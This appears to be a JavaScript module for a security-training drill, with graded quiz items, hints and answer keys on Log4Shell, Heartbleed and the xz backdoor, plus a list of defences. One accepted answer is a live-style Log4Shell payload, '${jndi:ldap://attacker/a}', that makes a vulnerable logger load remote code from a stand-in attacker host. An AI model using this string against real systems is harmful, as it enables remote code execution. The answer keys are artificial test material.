import { drill } from './drill.js';

// CVE case studies, three levels. The blind step draws the common root across
// Log4Shell, Heartbleed and xz: misplaced trust. Toy targets only.
export default drill([
  {
    level: 'guided', title: 'Poison a log line',
    show: [['A toy app logs every request\'s User-Agent, and the logger expands ${...} lookups', 'log("GET /  User-Agent=" + userAgent)']],
    hints: ['Log4j expanded ${...} expressions inside logged messages.', 'One lookup type fetched and ran a remote class.', 'It began ${jndi: ...'],
    ask: { label: 'What do you set the User-Agent to, to make the logger reach out and run code?', placeholder: '${...}', is: '${jndi:ldap://attacker/a}',
      accept: [/\$\{jndi/i, /jndi:/i], not: 'Mozilla/5.0',
      say: 'Right. ${jndi:ldap://...} made Log4j fetch and run a remote class, just from being logged.',
      near: [[/^\$\{/, 'Right shape. The dangerous lookup that loads remote code is jndi.']] },
  },
  {
    level: 'guided', title: 'Why logging ran code',
    show: [['You never "executed" anything; you only got it logged', 'the payload went in a header the app logs']],
    hints: ['The log pipeline is code too.', 'The library expanded the ${...} expression.', 'And the jndi lookup fetched and ran a remote class.'],
    pick: [
      { id: 'interp', text: 'The logging library interpreted the data as an expression and performed a lookup that loaded remote code', right: true, say: 'Right. Data became instructions inside the logging layer: the oldest mistake, in a surprising place.' },
      { id: 'file', text: 'The log file itself was executable', say: 'The file was never run; the library expanded the expression as it logged.' },
      { id: 'os', text: 'The operating system ran the log automatically', say: 'No; Log4j itself did the lookup while formatting the message.' },
    ],
  },
  {
    level: 'hinted', title: 'A trusted length (Heartbleed)',
    hints: ['The length comes from the attacker and is never checked.'],
    show: [['A different famous bug: a heartbeat echoes back "claimed" bytes', 'claimed = 48;   // attacker claims 48 but sent 4\nfor i in 0..claimed: send(buf[i])   // no check']],
    pick: [
      { id: 'overread', text: 'A missing bounds check: it reads past the buffer into adjacent memory and leaks it (keys, data)', right: true, say: 'Right. Heartbleed leaked up to 64KB of server memory per request, including private keys.' },
      { id: 'dos', text: 'A denial of service only', say: 'It leaks memory, not just availability; the over-read returns secret bytes.' },
      { id: 'inject', text: 'SQL injection', say: 'No SQL here; the bug is trusting a length and reading out of bounds.' },
    ],
  },
  {
    level: 'hinted', title: 'Fix Log4Shell',
    hints: ['The real remedy changes the library, not the input.'],
    show: [['Options on the table', 'a) upgrade Log4j / disable message lookups / remove JndiLookup\nb) a WAF rule blocking the literal ${jndi:']],
    pick: [
      { id: 'upgrade', text: 'Upgrade Log4j (and disable message lookups / remove JndiLookup where you cannot upgrade yet)', right: true, say: 'Right. Stop the library interpreting logged data as expressions.' },
      { id: 'waf', text: 'Add a WAF rule for ${jndi: and call it done', say: 'A stopgap only: nested and alternate encodings bypass it. Patch the library.' },
      { id: 'rename', text: 'Rename the logged field', say: 'The attacker puts the payload in any logged field; renaming one changes nothing.' },
    ],
  },
  {
    level: 'blind', title: 'The common root',
    show: [['Three landmark CVEs', 'Log4Shell: logged data interpreted as code\nHeartbleed: an attacker-supplied length trusted without checking\nxz: a trusted upstream dependency quietly backdoored']],
    hints: [],
    pick: [
      { id: 'trust', text: 'Each is misplaced trust: data trusted as code, a length trusted without checking, a dependency trusted blindly', right: true, say: 'Right. Different mechanisms, one theme: something was believed instead of verified.' },
      { id: 'weakcrypto', text: 'All three were weak-encryption bugs', say: 'None of them was about cipher strength; the common thread is misplaced trust.' },
      { id: 'passwords', text: 'All three were password problems', say: 'No passwords involved; look at what each system trusted without checking.' },
    ],
  },
  {
    level: 'blind', title: 'Defend against all three', repair: true,
    hints: [],
    tick: { button: 'Apply the defences', say: 'Do not interpret data as code, check every input length, verify and minimise dependencies, patch fast, and limit blast radius: the whole course, aimed at the landmark bugs.',
      list: [
        { id: 'nointerp', text: 'Never let a logging or templating layer interpret untrusted data as expressions', right: true, say: 'Closes the Log4Shell class.' },
        { id: 'bound', text: 'Check every length, offset and size that comes from input', right: true, say: 'Closes the Heartbleed class.' },
        { id: 'deps', text: 'Pin, verify and minimise dependencies; use reproducible builds and an SBOM', right: true, say: 'Closes the xz-style supply-chain class.' },
        { id: 'patch', text: 'Patch exposed services fast, because a released fix reveals the bug', right: true, say: 'Shrinks the n-day window that made WannaCry.' },
        { id: 'blast', text: 'Least privilege and segmentation, so one bug is not total', right: true, say: 'Limits what any single failure can reach.' },
        { id: 'trustlib', text: 'Trust the logging library to handle input safely', say: 'That assumption is exactly what Log4Shell punished.' },
        { id: 'wafonly', text: 'Rely on a WAF rule as the only fix', say: 'Bypassable; a stopgap, not a remedy.' },
      ] },
  },
]);
